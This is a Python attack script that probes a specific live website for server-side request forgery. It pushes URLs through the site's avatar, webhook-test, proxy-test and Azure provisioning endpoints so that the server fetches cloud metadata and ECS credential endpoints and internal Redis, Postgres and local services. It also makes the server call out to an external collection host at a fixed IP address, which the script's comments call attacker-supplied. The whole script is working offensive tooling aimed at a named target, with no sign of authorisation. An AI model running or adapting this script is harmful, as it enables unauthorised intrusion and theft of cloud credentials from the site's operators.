#!/usr/bin/env python3
import json, time, urllib.request, urllib.error, datetime

BASE = "https://richguyone.com"
HUB = "http://176.53.158.34"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"

def req(url, method="GET", body=None, headers=None, timeout=25):
    h = {"User-Agent": UA, "Accept": "*/*"}
    if headers: h.update(headers)
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        h.setdefault("Content-Type", "application/json")
    r = urllib.request.Request(url, data=data, method=method, headers=h)
    t0 = time.time()
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            b = resp.read(20000)
            return resp.status, round(time.time()-t0, 2), resp.headers.get("Content-Type"), b[:600].decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        b = e.read(20000)
        return e.code, round(time.time()-t0, 2), e.headers.get("Content-Type"), b[:600].decode("utf-8", "replace")
    except Exception as e:
        return 0, round(time.time()-t0, 2), "", repr(e)[:300]

def show(name, res):
    st, dt, ct, b = res
    print(f"{name} | {st} | {dt}s | {ct} | {b.replace(chr(10),' ')[:500]}", flush=True)

print("START", datetime.datetime.now(datetime.timezone.utc).isoformat(), flush=True)
ORIG = {"Origin": BASE, "Referer": BASE + "/"}

show("home", req(BASE + "/"))
show("avatar_hub", req(BASE + "/api/avatar?u=http%3A%2F%2F176.53.158.34%2Fapi%2Fx%2F245883-av5&v=1"))
show("avatar_hub80", req(BASE + "/api/avatar?u=http%3A%2F%2F176.53.158.34%3A80%2Fapi%2Fx%2F245883-av6&v=1"))
show("avatar_ecs", req(BASE + "/api/avatar?u=http%3A%2F%2F169.254.170.2%2Fv2%2Fcredentials&v=1"))
show("avatar_meta", req(BASE + "/api/avatar?u=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F&v=1"))
show("avatar_redis", req(BASE + "/api/avatar?u=http%3A%2F%2F127.0.0.1%3A6379%2F&v=1"))
show("avatar_pg", req(BASE + "/api/avatar?u=http%3A%2F%2F127.0.0.1%3A5432%2F&v=1"))
show("avatar_local3000", req(BASE + "/api/avatar?u=http%3A%2F%2F127.0.0.1%3A3000%2Fapi%2Fstatus&v=1"))
show("avatar_local80", req(BASE + "/api/avatar?u=http%3A%2F%2F127.0.0.1%2F&v=1"))

# alert webhook test (server-side fetch of arbitrary URL)
show("webhook_feishu", req(BASE + "/api/kvtgemeni/google/webhook-test", "POST",
    {"taskId": "kvtgemeni", "platform": "feishu", "webhookUrl": HUB + "/api/x/245883-wh1", "chatId": "", "secret": "", "keyword": ""}, ORIG))
show("webhook_telegram", req(BASE + "/api/kvtgemeni/google/webhook-test", "POST",
    {"taskId": "kvtgemeni", "platform": "telegram", "webhookUrl": HUB + "/api/x/245883-wh2", "chatId": "1", "secret": "", "keyword": ""}, ORIG))

# proxy-test: server connects to attacker-supplied proxy URL
show("proxy_test", req(BASE + "/api/kvtgemeni/google/proxy-test", "POST",
    {"taskId": "kvtgemeni", "protocol": "http", "proxyUrl": HUB + ":80"}, ORIG))
# azure-auto-provision test_proxy returns exitIp/latencyMs
show("azure_test_proxy", req(BASE + "/api/azure-auto-provision", "POST",
    {"action": "test_proxy", "proxy": HUB + ":80"}, ORIG))

time.sleep(2)
print("END", datetime.datetime.now(datetime.timezone.utc).isoformat(), flush=True)
